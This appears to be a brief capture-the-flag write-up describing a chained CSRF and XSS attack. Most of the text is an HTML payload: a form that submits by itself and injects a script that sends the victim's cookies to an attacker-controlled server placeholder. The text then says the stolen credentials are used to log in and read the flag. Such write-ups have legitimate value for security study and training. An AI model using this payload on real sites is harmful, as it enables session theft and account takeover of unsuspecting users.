

## Chain CSRF with XSS To leak cookies


## payload

```html
<form id='f' action"the ephemeral endpoint without the paramters" method="GET">
	<input type="hidden" name="msg" value="<script>document.location ='<ourserver>/' + document.cookie</script>">
</form>
<script>
	document.getElementById('f').submit();
</script>
```

## Result



Now we use this creds to login and read the flag.
![](pics/{5BD0DCDB-9D61-47C2-A989-296D9DEDEBB2}.png)
